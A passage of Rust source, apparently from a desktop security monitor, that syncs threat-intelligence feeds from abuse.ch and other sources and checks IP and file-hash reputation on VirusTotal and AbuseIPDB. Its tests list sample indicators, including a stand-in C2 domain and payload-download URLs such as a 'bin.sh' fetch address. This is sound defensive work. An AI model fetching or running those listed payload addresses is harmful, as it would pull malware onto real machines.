fn fetch_custom(settings: &Settings) -> Result<Indicators, String> {
    let src = settings.intel_feed_url.trim();
    let bytes = read_source_bytes(src, MAX_FEED_BYTES)?;
    parse_bytes(&bytes)
}

fn abusech_key(settings: &Settings) -> String {
    settings.abusech_auth_key.trim().to_string()
}

fn abusech_status_error(source: &str, resp: &http::HttpResp) -> String {
    let hint = match resp.status {
        401 | 403 => "（Auth-Key 无效或无权限）",
        404 => "（导出地址不存在或已变更）",
        410 => "（旧导出地址已停用，需要 Auth-Key）",
        429 => "（请求过于频繁，请稍后再试）",
        _ => "",
    };
    format!(
        "{source} 返回 HTTP {}{hint}: {}",
        resp.status,
        truncate(&resp.text(), 120)
    )
}

fn fetch_malwarebazaar(settings: &Settings) -> Result<Indicators, String> {
    let key = abusech_key(settings);
    let url = format!("https://mb-api.abuse.ch/v2/files/exports/{key}/recent.csv");
    let resp = http::get(&url, &[], MAX_FEED_BYTES).map_err(|e| format!("MalwareBazaar {e}"))?;
    if resp.status != 200 {
        return Err(abusech_status_error("MalwareBazaar", &resp));
    }
    parse_bytes(&resp.body).map_err(|e| format!("MalwareBazaar {e}"))
}

fn fetch_threatfox(settings: &Settings) -> Result<Indicators, String> {
    let key = abusech_key(settings);
    let url = format!("https://threatfox-api.abuse.ch/v2/files/exports/{key}/full.csv.zip");
    let resp = http::get(&url, &[], MAX_FEED_BYTES).map_err(|e| format!("ThreatFox {e}"))?;
    if resp.status != 200 {
        return Err(abusech_status_error("ThreatFox", &resp));
    }
    parse_bytes(&resp.body).map_err(|e| format!("ThreatFox {e}"))
}

fn fetch_urlhaus(settings: &Settings) -> Result<Indicators, String> {
    let key = abusech_key(settings);
    let url = format!("https://urlhaus-api.abuse.ch/v2/files/exports/{key}/recent.csv");
    let resp = http::get(&url, &[], MAX_FEED_BYTES).map_err(|e| format!("URLhaus {e}"))?;
    if resp.status != 200 {
        return Err(abusech_status_error("URLhaus", &resp));
    }
    parse_bytes(&resp.body).map_err(|e| format!("URLhaus {e}"))
}

fn fetch_tweetfeed() -> Result<Indicators, String> {
    let resp = http::get(TWEETFEED_TODAY, &[], MAX_FEED_BYTES)
        .map_err(|e| format!("TweetFeed {e}"))?;
    if resp.status != 200 {
        return Err(format!("TweetFeed 返回 HTTP {}", resp.status));
    }
    parse_bytes(&resp.body).map_err(|e| format!("TweetFeed {e}"))
}

/// 聚合 ThreatFeeds.io 各免费源结果，生成合并指标、摘要与逐子源状态
fn summarize_threatfeeds(
    total: usize,
    collected: Vec<Vec<(String, Result<Indicators, String>)>>,
) -> Result<(Indicators, String, Vec<SourceStatus>), String> {
    let mut merged = Indicators::default();
    let mut ok = 0usize;
    let mut failed = 0usize;
    let mut children: Vec<SourceStatus> = Vec::new();
    for group in collected {
        for (name, result) in group {
            match result {
                Ok(ind) => {
                    ok += 1;
                    let count = ind.len();
                    merged.merge_capped(ind);
                    children.push(SourceStatus {
                        name,
                        status: "成功".into(),
                        count,
                        detail: format!("{count} IOC"),
                        updated_at: now_text(),
                        children: Vec::new(),
                    });
                }
                Err(e) => {
                    failed += 1;
                    children.push(SourceStatus {
                        name,
                        status: "失败".into(),
                        count: 0,
                        detail: truncate(&e, 180),
                        updated_at: now_text(),
                        children: Vec::new(),
                    });
                }
            }
        }
    }
    // 失败子源排在前面，便于界面直接定位问题源
    children.sort_by(|a, b| {
        let fa = a.status != "成功";
        let fb = b.status != "成功";
        fb.cmp(&fa).then_with(|| a.name.cmp(&b.name))
    });
    if ok == 0 {
        let failed_names: Vec<String> = children
            .iter()
            .take(5)
            .map(|c| format!("{}({})", c.name, truncate(&c.detail, 48)))
            .collect();
        return Err(format!(
            "ThreatFeeds.io 全部免费源拉取失败: {}",
            failed_names.join("; ")
        ));
    }
    let mut detail = format!("成功 {ok}/{total} 个免费源");
    if failed > 0 {
        detail.push_str(&format!("，失败 {failed}"));
    }
    Ok((merged, detail, children))
}

fn fetch_threatfeeds() -> Result<(Indicators, String, Vec<SourceStatus>), String> {
    let page = http::get(THREATFEEDS_PAGE, &[], MAX_SUBFEED_BYTES)
        .map_err(|e| format!("ThreatFeeds.io {e}"))?;
    if page.status != 200 {
        return Err(format!("ThreatFeeds.io 返回 HTTP {}", page.status));
    }
    let feeds = parse_threatfeeds_directory(&page.text());
    if feeds.is_empty() {
        return Err("ThreatFeeds.io 未解析到可用免费源".into());
    }
    let total = feeds.len();
    let chunk = (total + THREATFEEDS_WORKERS - 1) / THREATFEEDS_WORKERS;
    let groups: Vec<Vec<(String, String)>> = feeds.chunks(chunk.max(1)).map(|c| c.to_vec()).collect();
    let collected: Vec<Vec<(String, Result<Indicators, String>)>> = std::thread::scope(|scope| {
        let handles: Vec<_> = groups
            .into_iter()
            .map(|group| {
                scope.spawn(move || {
                    let mut out = Vec::new();
                    for (name, url) in group {
                        let result = (|| {
                            let resp = http::get(&url, &[], MAX_SUBFEED_BYTES)
                                .map_err(|e| format!("{e}"))?;
                            if resp.status != 200 {
                                return Err(format!("HTTP {}", resp.status));
                            }
                            parse_bytes(&resp.body)
                        })();
                        out.push((name, result));
                    }
                    out
                })
            })
            .collect();
        handles
            .into_iter()
            .filter_map(|h| h.join().ok())
            .collect()
    });
    summarize_threatfeeds(total, collected)
}

/// 是否已配置至少一个可执行的情报源（供启动与定时刷新判断）
pub fn has_configured_sources(settings: &Settings) -> bool {
    if !settings.intel_feed_url.trim().is_empty() {
        return true;
    }
    if settings.intel_source_tweetfeed || settings.intel_source_threatfeeds {
        return true;
    }
    let key = !settings.abusech_auth_key.trim().is_empty();
    key && (settings.intel_source_malwarebazaar
        || settings.intel_source_threatfox
        || settings.intel_source_urlhaus)
}

/// 一次多源同步的结果
#[derive(Clone, Debug)]
pub struct SyncOutcome {
    pub store: IntelStore,
    pub added: usize,
    pub message: String,
}

/// 聚合所有已启用情报源并写入指定存储路径
pub fn sync_all_into(settings: &Settings, path: &Path) -> Result<SyncOutcome, String> {
    let key_present = !settings.abusech_auth_key.trim().is_empty();
    let mut merged = Indicators::default();
    let mut sources: Vec<SourceStatus> = Vec::new();
    let mut success_names: Vec<String> = Vec::new();
    let mut errors: Vec<String> = Vec::new();
    let mut skipped: Vec<String> = Vec::new();

    let run = |name: &str,
                   enabled: bool,
                   needs_key: bool,
                   fetch: &mut dyn FnMut() -> Result<(Indicators, String), String>,
                   sources: &mut Vec<SourceStatus>,
                   merged: &mut Indicators,
                   success_names: &mut Vec<String>,
                   errors: &mut Vec<String>,
                   skipped: &mut Vec<String>| {
        if !enabled {
            return;
        }
        if needs_key && !key_present {
            skipped.push(name.to_string());
            sources.push(SourceStatus {
                name: name.to_string(),
                status: "跳过".into(),
                count: 0,
                detail: format!("未配置 abuse.ch Auth-Key（{ABUSECH_AUTH_HELP} 免费申请）"),
                updated_at: now_text(),
                children: Vec::new(),
            });
            return;
        }
        match fetch() {
            Ok((ind, detail)) => {
                let count = ind.len();
                merged.merge_capped(ind);
                success_names.push(format!("{name}({count})"));
                sources.push(SourceStatus {
                    name: name.to_string(),
                    status: "成功".into(),
                    count,
                    detail,
                    updated_at: now_text(),
                    children: Vec::new(),
                });
            }
            Err(e) => {
                errors.push(format!("{name}: {e}"));
                sources.push(SourceStatus {
                    name: name.to_string(),
                    status: "失败".into(),
                    count: 0,
                    detail: truncate(&e, 160),
                    updated_at: now_text(),
                    children: Vec::new(),
                });
            }
        }
    };

    run(
        "MalwareBazaar",
        settings.intel_source_malwarebazaar,
        true,
        &mut || fetch_malwarebazaar(settings).map(|i| (i, "最近 48 小时样本哈希".into())),
        &mut sources,
        &mut merged,
        &mut success_names,
        &mut errors,
        &mut skipped,
    );
    run(
        "ThreatFox",
        settings.intel_source_threatfox,
        true,
        &mut || fetch_threatfox(settings).map(|i| (i, "完整 IOC 导出".into())),
        &mut sources,
        &mut merged,
        &mut success_names,
        &mut errors,
        &mut skipped,
    );
    run(
        "URLhaus",
        settings.intel_source_urlhaus,
        true,
        &mut || fetch_urlhaus(settings).map(|i| (i, "近期恶意 URL".into())),
        &mut sources,
        &mut merged,
        &mut success_names,
        &mut errors,
        &mut skipped,
    );
    run(
        "TweetFeed",
        settings.intel_source_tweetfeed,
        false,
        &mut || fetch_tweetfeed().map(|i| (i, "X/Twitter 实时 IOC".into())),
        &mut sources,
        &mut merged,
        &mut success_names,
        &mut errors,
        &mut skipped,
    );
    let tf_enabled = settings.intel_source_threatfeeds;
    if tf_enabled {
        match fetch_threatfeeds() {
            Ok((ind, detail, children)) => {
                let count = ind.len();
                merged.merge_capped(ind);
                success_names.push(format!("ThreatFeeds.io({count})"));
                sources.push(SourceStatus {
                    name: "ThreatFeeds.io".into(),
                    status: "成功".into(),
                    count,
                    detail,
                    updated_at: now_text(),
                    children,
                });
            }
            Err(e) => {
                errors.push(format!("ThreatFeeds.io: {e}"));
                sources.push(SourceStatus {
                    name: "ThreatFeeds.io".into(),
                    status: "失败".into(),
                    count: 0,
                    detail: truncate(&e, 160),
                    updated_at: now_text(),
                    children: Vec::new(),
                });
            }
        }
    }
    if !settings.intel_feed_url.trim().is_empty() {
        match fetch_custom(settings) {
            Ok(ind) => {
                let count = ind.len();
                merged.merge_capped(ind);
                success_names.push(format!("自定义订阅({count})"));
                sources.push(SourceStatus {
                    name: "自定义订阅".into(),
                    status: "成功".into(),
                    count,
                    detail: truncate(settings.intel_feed_url.trim(), 120),
                    updated_at: now_text(),
                    children: Vec::new(),
                });
            }
            Err(e) => {
                errors.push(format!("自定义订阅: {e}"));
                sources.push(SourceStatus {
                    name: "自定义订阅".into(),
                    status: "失败".into(),
                    count: 0,
                    detail: truncate(&e, 160),
                    updated_at: now_text(),
                    children: Vec::new(),
                });
            }
        }
    }

    if success_names.is_empty() {
        let mut parts = Vec::new();
        if !skipped.is_empty() {
            parts.push(format!(
                "{} 缺少 abuse.ch Auth-Key（{ABUSECH_AUTH_HELP}）",
                skipped.join(" / ")
            ));
        }
        if !errors.is_empty() {
            parts.push(errors.join("; "));
        }
        if parts.is_empty() {
            parts.push("未启用任何威胁情报源".into());
        }
        return Err(format!("威胁情报同步失败：{}", parts.join("; ")));
    }

    let mut store = load_from(path);
    let old = Indicators {
        ips: store.ips.clone(),
        domains: store.domains.clone(),
        urls: store.urls.clone(),
        sha256: store.sha256.clone(),
    };
    let added = merged.ips.iter().filter(|x| !old.ips.contains(*x)).count()
        + merged.domains.iter().filter(|x| !old.domains.contains(*x)).count()
        + merged.urls.iter().filter(|x| !old.urls.contains(*x)).count()
        + merged.sha256.iter().filter(|x| !old.sha256.contains(*x)).count();
    let label = success_names.join(", ");
    store.replace_all(merged, sources, &label);
    save_to(path, &store)?;

    let mut message = format!(
        "威胁情报同步完成：新增 {added} 条 | {} | 来源 {}",
        store.summary(),
        truncate(&label, 160)
    );
    if !skipped.is_empty() {
        message.push_str(&format!(" | 跳过 {}", skipped.join("/")));
    }
    if !errors.is_empty() {
        message.push_str(&format!(" | 失败 {}", truncate(&errors.join("; "), 200)));
    }
    Ok(SyncOutcome {
        store,
        added,
        message,
    })
}

/// 同步所有已启用情报源并写入指定存储路径
pub fn sync_feed_into(settings: &Settings, path: &Path) -> Result<IntelStore, String> {
    sync_all_into(settings, path).map(|o| o.store)
}

/// 同步所有已启用情报源并返回状态摘要
pub fn sync_feed(settings: &Settings) -> Result<String, String> {
    let outcome = sync_all_into(settings, &store_path())?;
    Ok(outcome.message)
}

/// 同步订阅并更新共享状态（供 UI / 启动与定时后台线程使用）
pub fn sync_and_report(shared: &Arc<Mutex<Shared>>) -> Result<String, String> {
    let settings = shared.lock().unwrap().settings.clone();
    let outcome = sync_all_into(&settings, &store_path())?;
    {
        let mut s = shared.lock().unwrap();
        s.intel_status = outcome.store.summary();
        s.intel = outcome.store.clone();
        s.log(outcome.message.clone());
    }
    // 情报命中告警由 raise_tagged 统一触发通知；这里可选推送同步摘要
    if settings.notify_enabled && settings.notify_intel_sync && outcome.added > 0 && !settings.demo {
        let alert = Alert {
            id: 0,
            time: chrono::Local::now().format("%H:%M:%S").to_string(),
            severity: Severity::High,
            category: "情报".into(),
            title: "威胁情报同步更新".into(),
            detail: format!(
                "新增 {} 条 IOC | {}",
                outcome.added,
                truncate(&outcome.message, 800)
            ),
            pid: None,
            ip: None,
            auto_action: String::new(),
            acknowledged: false,
            attack: Vec::new(),
        };
        crate::core::notify::maybe_notify(&settings, &alert);
    }
    Ok(outcome.message)
}

/// 从 VirusTotal 响应中提取信誉判定（纯函数便于测试）
pub fn parse_virustotal_stats(target: &str, v: &serde_json::Value) -> Result<CachedVerdict, String> {
    let stats = v
        .get("data")
        .and_then(|d| d.get("attributes"))
        .and_then(|a| a.get("last_analysis_stats"))
        .ok_or_else(|| "VirusTotal 响应缺少 last_analysis_stats".to_string())?;
    let num = |k: &str| stats.get(k).and_then(|x| x.as_u64()).unwrap_or(0);
    let malicious = num("malicious");
    let suspicious = num("suspicious");
    let harmless = num("harmless");
    let undetected = num("undetected");
    let total = (malicious + suspicious + harmless + undetected).max(1);
    let score = (((malicious + suspicious) * 100) / total).min(100) as u8;
    Ok(CachedVerdict {
        target: target.to_string(),
        malicious: malicious >= 1,
        score,
        source: "VirusTotal".into(),
        detail: format!(
            "malicious={malicious} suspicious={suspicious} harmless={harmless} undetected={undetected}"
        ),
        checked_at: chrono::Local::now().timestamp(),
    })
}

/// 从 AbuseIPDB 响应中提取信誉判定（纯函数便于测试）
pub fn parse_abuseipdb(target: &str, v: &serde_json::Value) -> Result<CachedVerdict, String> {
    let data = v
        .get("data")
        .ok_or_else(|| "AbuseIPDB 响应缺少 data".to_string())?;
    let score = data
        .get("abuseConfidenceScore")
        .and_then(|x| x.as_u64())
        .unwrap_or(0)
        .min(100) as u8;
    let reports = data
        .get("totalReports")
        .and_then(|x| x.as_u64())
        .unwrap_or(0);
    let last = data
        .get("lastReportedAt")
        .and_then(|x| x.as_str())
        .unwrap_or("-");
    Ok(CachedVerdict {
        target: target.to_string(),
        malicious: score >= 25,
        score,
        source: "AbuseIPDB".into(),
        detail: format!("abuseConfidenceScore={score} totalReports={reports} lastReportedAt={last}"),
        checked_at: chrono::Local::now().timestamp(),
    })
}

fn query_virustotal(settings: &Settings, path: &str, target: &str) -> Result<CachedVerdict, String> {
    let key = settings.virustotal_api_key.trim();
    if key.is_empty() {
        return Err("未配置 VirusTotal API Key".into());
    }
    let url = format!("https://www.virustotal.com/api/v3/{path}");
    let resp = http::get(&url, &[("x-apikey", key)], 1024 * 1024)
        .map_err(|e| format!("VirusTotal {e}"))?;
    if !(200..300).contains(&resp.status) {
        return Err(format!(
            "VirusTotal HTTP {}: {}",
            resp.status,
            truncate(&resp.text(), 160)
        ));
    }
    let v: serde_json::Value = resp
        .json()
        .map_err(|e| format!("解析 VirusTotal 响应失败: {e}"))?;
    parse_virustotal_stats(target, &v)
}

fn query_abuseipdb(settings: &Settings, ip: &str) -> Result<CachedVerdict, String> {
    let key = settings.abuseipdb_api_key.trim();
    if key.is_empty() {
        return Err("未配置 AbuseIPDB API Key".into());
    }
    let url = format!(
        "https://api.abuseipdb.com/api/v2/check?ipAddress={ip}&maxAgeInDays=90"
    );
    let resp = http::get(
        &url,
        &[("Key", key), ("Accept", "application/json")],
        1024 * 1024,
    )
    .map_err(|e| format!("AbuseIPDB {e}"))?;
    if !(200..300).contains(&resp.status) {
        return Err(format!(
            "AbuseIPDB HTTP {}: {}",
            resp.status,
            truncate(&resp.text(), 160)
        ));
    }
    let v: serde_json::Value = resp
        .json()
        .map_err(|e| format!("解析 AbuseIPDB 响应失败: {e}"))?;
    parse_abuseipdb(ip, &v)
}

/// 查询 IP 在线信誉：优先 VirusTotal，失败或未配置时尝试 AbuseIPDB
pub fn query_ip_online(settings: &Settings, ip: &str) -> Result<CachedVerdict, String> {
    let ip = guard::validate_ip(ip)?;
    let mut last_err = String::from("未配置 VirusTotal / AbuseIPDB API Key");
    if !settings.virustotal_api_key.trim().is_empty() {
        match query_virustotal(settings, &format!("ip_addresses/{ip}"), &ip) {
            Ok(v) => return Ok(v),
            Err(e) => last_err = e,
        }
    }
    if !settings.abuseipdb_api_key.trim().is_empty() {
        return query_abuseipdb(settings, &ip);
    }
    Err(last_err)
}

/// 查询文件哈希在线信誉（VirusTotal）
pub fn query_hash_online(settings: &Settings, hash: &str) -> Result<CachedVerdict, String> {
    let h = hash.trim().to_ascii_lowercase();
    if !is_sha256(&h) {
        return Err("非法 SHA-256 哈希".into());
    }
    query_virustotal(settings, &format!("files/{h}"), &h)
}

fn has_online_key(settings: &Settings) -> bool {
    !settings.virustotal_api_key.trim().is_empty()
        || !settings.abuseipdb_api_key.trim().is_empty()
}

fn should_attempt(key: &str) -> bool {
    static ATTEMPTS: OnceLock<Mutex<HashMap<String, i64>>> = OnceLock::new();
    let map = ATTEMPTS.get_or_init(|| Mutex::new(HashMap::new()));
    let now = chrono::Local::now().timestamp();
    let mut g = map.lock().unwrap();
    if g.len() > 4096 {
        g.clear();
    }
    if let Some(last) = g.get(key) {
        if now - *last < ATTEMPT_COOLDOWN_SECS {
            return false;
        }
    }
    g.insert(key.to_string(), now);
    true
}

/// 可执行文件 SHA-256 缓存（按路径 + mtime + 大小失效）
type HashCacheMap = HashMap<String, (u64, u64, Option<String>)>;

fn hash_cache() -> &'static Mutex<HashCacheMap> {
    static CACHE: OnceLock<Mutex<HashCacheMap>> = OnceLock::new();
    CACHE.get_or_init(|| Mutex::new(HashMap::new()))
}

struct HashQueue {
    pending: VecDeque<String>,
    queued: HashSet<String>,
}

fn hash_queue() -> &'static Mutex<HashQueue> {
    static QUEUE: OnceLock<Mutex<HashQueue>> = OnceLock::new();
    QUEUE.get_or_init(|| {
        Mutex::new(HashQueue {
            pending: VecDeque::new(),
            queued: HashSet::new(),
        })
    })
}

fn hash_file_stamp(path: &str) -> Option<(u64, u64)> {
    let meta = std::fs::metadata(path).ok()?;
    if !meta.is_file() {
        return None;
    }
    let mtime = meta
        .modified()
        .ok()
        .and_then(|t| t.duration_since(std::time::UNIX_EPOCH).ok())
        .map(|d| d.as_secs())
        .unwrap_or(0);
    Some((mtime, meta.len()))
}

fn hash_cache_get(path: &str, mtime: u64, size: u64) -> Option<Option<String>> {
    let g = hash_cache().lock().ok()?;
    g.get(path)
        .filter(|(m, s, _)| *m == mtime && *s == size)
        .map(|(_, _, h)| h.clone())
}

fn hash_cache_put(path: &str, mtime: u64, size: u64, hash: Option<String>) {
    if let Ok(mut g) = hash_cache().lock() {
        if g.len() > MAX_CACHED_HASHES {
            g.clear();
        }
        g.insert(path.to_string(), (mtime, size, hash));
    }
}

/// 用户目录 / 临时目录 / 非系统盘路径优先预热哈希
fn hash_priority_path(path: &str) -> bool {
    let p = path.replace('\\', "/").to_ascii_lowercase();
    let priority = [
        "/users/",
        "/applications/",
        "/private/tmp/",
        "/tmp/",
        "/var/tmp/",
        "/opt/",
        "/usr/local/",
        "/library/",
    ];
    if priority.iter().any(|pre| p.starts_with(pre)) {
        return true;
    }
    // Windows：排除 C:\Windows 系统目录，其余用户/临时/应用目录优先
    p.len() > 2
        && p.as_bytes()[1] == b':'
        && !p.starts_with("c:/windows/")
}

fn enqueue_hash(path: &str) {
    if let Ok(mut q) = hash_queue().lock() {
        if q.queued.contains(path) || q.pending.len() >= 4096 {
            return;
        }
        if hash_priority_path(path) {
            q.pending.push_front(path.to_string());
        } else {
            q.pending.push_back(path.to_string());
        }
        q.queued.insert(path.to_string());
    }
    ensure_hash_worker();
}

fn ensure_hash_worker() {
    static STARTED: OnceLock<()> = OnceLock::new();
    let _ = STARTED.get_or_init(|| {
        let _ = std::thread::Builder::new()
            .name("rg-hash-warmup".into())
            .spawn(|| loop {
                let next = match hash_queue().lock() {
                    Ok(mut q) => {
                        let p = q.pending.pop_front();
                        if let Some(ref path) = p {
                            q.queued.remove(path);
                        }
                        p
                    }
                    Err(_) => None,
                };
                match next {
                    Some(path) => {
                        if let Some((mtime, size)) = hash_file_stamp(&path) {
                            if hash_cache_get(&path, mtime, size).is_none() {
                                let hash = sha256_file(Path::new(&path)).ok();
                                hash_cache_put(&path, mtime, size, hash);
                            }
                        }
                        // 后台慢速预热：文件之间主动让出间隔，避免启动瞬间磁盘 / CPU 抖动
                        std::thread::sleep(std::time::Duration::from_millis(120));
                    }
                    None => std::thread::sleep(std::time::Duration::from_millis(400)),
                }
            });
    });
}

pub fn file_sha256_cached(path: &str) -> Option<String> {
    let (mtime, size) = hash_file_stamp(path)?;
    if let Some(hit) = hash_cache_get(path, mtime, size) {
        return hit;
    }
    let hash = sha256_file(Path::new(path)).ok();
    hash_cache_put(path, mtime, size, hash.clone());
    hash
}

/// 仅返回已缓存哈希；未命中时投入后台慢速预热队列并返回 None，避免检测热路径集中计算哈希
pub fn file_sha256_cached_or_queue(path: &str) -> Option<String> {
    let (mtime, size) = hash_file_stamp(path)?;
    if let Some(hit) = hash_cache_get(path, mtime, size) {
        return hit;
    }
    enqueue_hash(path);
    None
}

fn is_external_ip(ip: &str) -> bool {
    let Ok(addr) = ip.trim().parse::<IpAddr>() else {
        return false;
    };
    match addr {
        IpAddr::V4(v4) => {
            !(v4.is_private()
                || v4.is_loopback()
                || v4.is_link_local()
                || v4.is_unspecified()
                || v4.is_multicast()
                || v4.is_broadcast())
        }
        IpAddr::V6(v6) => !(v6.is_loopback() || v6.is_unspecified() || v6.is_multicast()),
    }
}

/// 检测循环中调用：对可疑外联 IP 与危险进程哈希异步做在线信誉查询
pub fn enrich_async(shared: &Arc<Mutex<Shared>>, snap: &Snapshot) {
    let (settings, intel) = {
        let s = shared.lock().unwrap();
        (s.settings.clone(), s.intel.clone())
    };
    if !settings.intel_enabled || settings.demo || !has_online_key(&settings) {
        return;
    }

    let mut ips: Vec<String> = Vec::new();
    for c in &snap.con {
        let rip = c.remote_address.trim().to_string();
        if !is_external_ip(&rip) || ips.contains(&rip) || ips.len() >= MAX_IPS_PER_ROUND {
            continue;
        }
        if intel.verdict_for(&verdict_key("ip", &rip)).is_some() {
            continue;
        }
        if intel.ips.contains(&rip) {
            continue;
        }
        if !should_attempt(&verdict_key("ip", &rip)) {
            continue;
        }
        ips.push(rip);
    }

    let mut hashes: Vec<(String, String)> = Vec::new();
    {
        let s = shared.lock().unwrap();
        for pid in &s.danger_pids {
            if hashes.len() >= MAX_HASHES_PER_ROUND {
                break;
            }
            if let Some(exe) = s
                .procs
                .iter()
                .find(|p| p.process_id == *pid)
                .and_then(|p| p.executable_path.clone())
            {
                let Some(h) = file_sha256_cached_or_queue(&exe) else {
                    continue;
                };
                if intel.sha256.contains(&h) {
                    continue;
                }
                if intel.verdict_for(&verdict_key("sha256", &h)).is_some() {
                    continue;
                }
                if !should_attempt(&verdict_key("sha256", &h)) {
                    continue;
                }
                if !hashes.iter().any(|(_, x)| x == &h) {
                    hashes.push((exe, h));
                }
            }
        }
    }

    if ips.is_empty() && hashes.is_empty() {
        return;
    }
    let shared2 = shared.clone();
    std::thread::spawn(move || {
        for ip in ips {
            match query_ip_online(&settings, &ip) {
                Ok(verdict) => {
                    let bad = verdict.malicious;
                    let detail = verdict.detail.clone();
                    let source = verdict.source.clone();
                    let score = verdict.score;
                    let mut s = shared2.lock().unwrap();
                    s.intel.cache_verdict(verdict_key("ip", &ip), verdict);
                    s.intel_status = s.intel.summary();
                    if bad {
                        let pid = s
                            .conns
                            .iter()
                            .find(|c| c.remote_address == ip)
                            .map(|c| c.owning_process);
                        let detail = format!(
                            "IP {} | {} 恶意评分 {} | {}",
                            ip, source, score, detail
                        );
                        s.raise_tagged(
                            Severity::Critical,
                            "网络",
                            "连接威胁情报恶意 IP",
                            &detail,
                            pid,
                            Some(ip.clone()),
                            format!("intel:ip:{ip}"),
                            vec!["T1071".into()],
                        );
                        if let Some(pid) = pid {
                            s.danger_pids.insert(pid);
                            s.danger_reason.insert(pid, "威胁情报恶意 IP".into());
                        }
                        refresh_risk(&mut s);
                    }
                    let store = s.intel.clone();
                    drop(s);
                    let _ = save_store(&store);
                }
                Err(e) => {
                    if let Ok(mut s) = shared2.lock() {
                        s.log(format!("威胁情报查询失败 {ip}: {e}"));
                    }
                }
            }
        }
        for (exe, hash) in hashes {
            match query_hash_online(&settings, &hash) {
                Ok(verdict) => {
                    let bad = verdict.malicious;
                    let source = verdict.source.clone();
                    let score = verdict.score;
                    let detail = verdict.detail.clone();
                    let mut s = shared2.lock().unwrap();
                    s.intel.cache_verdict(verdict_key("sha256", &hash), verdict);
                    s.intel_status = s.intel.summary();
                    if bad {
                        let pid = s
                            .procs
                            .iter()
                            .find(|p| p.executable_path.as_deref() == Some(exe.as_str()))
                            .map(|p| p.process_id);
                        s.raise_tagged(
                            Severity::Critical,
                            "进程",
                            "进程命中威胁情报恶意哈希",
                            &format!(
                                "SHA-256 {} | {} 恶意评分 {} | {} | {}",
                                truncate(&hash, 16),
                                source,
                                score,
                                detail,
                                truncate(&exe, 160)
                            ),
                            pid,
                            None,
                            format!("intel:hash:{hash}"),
                            vec!["T1204".into()],
                        );
                        if let Some(pid) = pid {
                            s.danger_pids.insert(pid);
                            s.danger_reason.insert(pid, "威胁情报恶意哈希".into());
                        }
                        refresh_risk(&mut s);
                    }
                    let store = s.intel.clone();
                    drop(s);
                    let _ = save_store(&store);
                }
                Err(e) => {
                    if let Ok(mut s) = shared2.lock() {
                        s.log(format!(
                            "威胁情报哈希查询失败 {}: {e}",
                            truncate(&hash, 16)
                        ));
                    }
                }
            }
        }
    });
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::io::Write;

    fn offline_custom_settings(feed: &str) -> Settings {
        Settings {
            intel_feed_url: feed.to_string(),
            intel_source_malwarebazaar: false,
            intel_source_threatfox: false,
            intel_source_urlhaus: false,
            intel_source_tweetfeed: false,
            intel_source_threatfeeds: false,
            ..Settings::default()
        }
    }

    #[test]
    fn private_and_special_ips_never_match_intel() {
        let mut store = IntelStore::default();
        for ip in [
            "127.0.0.1",
            "10.0.0.8",
            "172.16.1.2",
            "192.168.1.10",
            "169.254.10.20",
            "224.0.0.1",
            "::1",
            "fc00::1",
            "fe80::1",
            "203.0.113.66",
        ] {
            store.ips.insert(ip.to_string());
        }
        assert!(store.is_bad_ip("127.0.0.1").is_none());
        assert!(store.is_bad_ip("192.168.1.10").is_none());
        assert!(store.is_bad_ip("169.254.10.20").is_none());
        assert!(store.is_bad_ip("::1").is_none());
        assert!(store.is_bad_ip("fc00::1").is_none());
        assert!(store.is_bad_ip("fe80::1").is_none());
        assert!(store.is_bad_ip("203.0.113.66").is_some());
    }

    #[test]
    fn parses_feed_json_and_plaintext() {
        let json = r#"{
            "ips": ["203.0.113.66", "not-an-ip"],
            "sha256": ["E3B0C44298FC1C149AFBF4C8996FB92427AE41E4649B934CA495991B7852B855"]
        }"#;
        let (ips, hashes) = parse_feed(json).unwrap();
        assert_eq!(ips, vec!["203.0.113.66"]);
        assert_eq!(hashes.len(), 1);
        assert!(hashes[0].starts_with("e3b0c442"));

        let iocs = r#"[{"type":"ip","value":"203.0.113.9"},{"indicator":"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa"}]"#;
        let (ips, hashes) = parse_feed(iocs).unwrap();
        assert_eq!(ips, vec!["203.0.113.9"]);
        assert_eq!(hashes, vec!["a".repeat(64)]);

        let text = "# comment\n198.51.100.7\nbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb\n";
        let (ips, hashes) = parse_feed(text).unwrap();
        assert_eq!(ips, vec!["198.51.100.7"]);
        assert_eq!(hashes.len(), 1);
        assert!(parse_feed("   ").is_err());
        assert!(parse_feed("no indicators here").is_err());
    }

    #[test]
    fn parses_vendor_csv_formats() {
        // ThreatFox 导出 CSV（ioc_value + ioc_type）
        let tf = "first_seen_utc,ioc_id,ioc_value,ioc_type,threat_type,malware_printable,confidence_level\n\
2026-12-19 00:00:00,1,198.51.100.20:443,ip:port,botnet_c2,AsyncRAT,90\n\
2026-12-19 00:00:01,2,evil-c2.example,domain,botnet_c2,AsyncRAT,90\n\
2026-12-19 00:00:02,3,https://evil-c2.example/payload.exe,url,payload_delivery,AsyncRAT,90\n";
        let ind = parse_indicators(tf);
        assert!(ind.ips.contains("198.51.100.20"));
        assert!(ind.domains.contains("evil-c2.example"));
        assert!(ind.urls.contains("https://evil-c2.example/payload.exe"));

        // URLhaus CSV（# 注释头 + url 列，跳过 urlhaus_link 列）
        let urlhaus = "# URLhaus recent\n\
id,dateadded,url,url_status,last_online,threat,tags,urlhaus_link,reporter\n\
100,2026-12-19 00:00:00,http://198.51.100.30/bin.sh,online,2026-12-19,malware_download,\"elf,sh\",https://urlhaus.abuse.ch/url/100/,tester\n";
        let ind = parse_indicators(urlhaus);
        assert!(ind.ips.contains("198.51.100.30"));
        assert!(ind.urls.contains("http://198.51.100.30/bin.sh"));
        assert!(!ind.domains.contains("urlhaus.abuse.ch"));

        // MalwareBazaar CSV（sha256_hash 列）
        let mb = "first_seen_utc,sha256_hash,md5_hash,reporter,file_name,signature\n\
2026-12-19 00:00:00,cccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccccc,dddddddddddddddddddddddddddddddd,tester,payload.exe,AsyncRAT\n";
        let ind = parse_indicators(mb);
        assert!(ind.sha256.contains(&"c".repeat(64)));
        assert!(ind.sha256.len() == 1);

        // TweetFeed 无表头 CSV
        let tweet = "2026-12-19 00:00:39,PhishStats,domain,3dw.com.br,#phishing,https://x.com/PhishStats/status/1\n\
2026-12-19 00:00:39,PhishStats,url,https://3dw.com.br/?gclid=abc,#phishing,https://x.com/PhishStats/status/1\n\
2026-12-19 00:00:39,PhishStats,ip,148.113.218.46,#phishing,https://x.com/PhishStats/status/1\n\
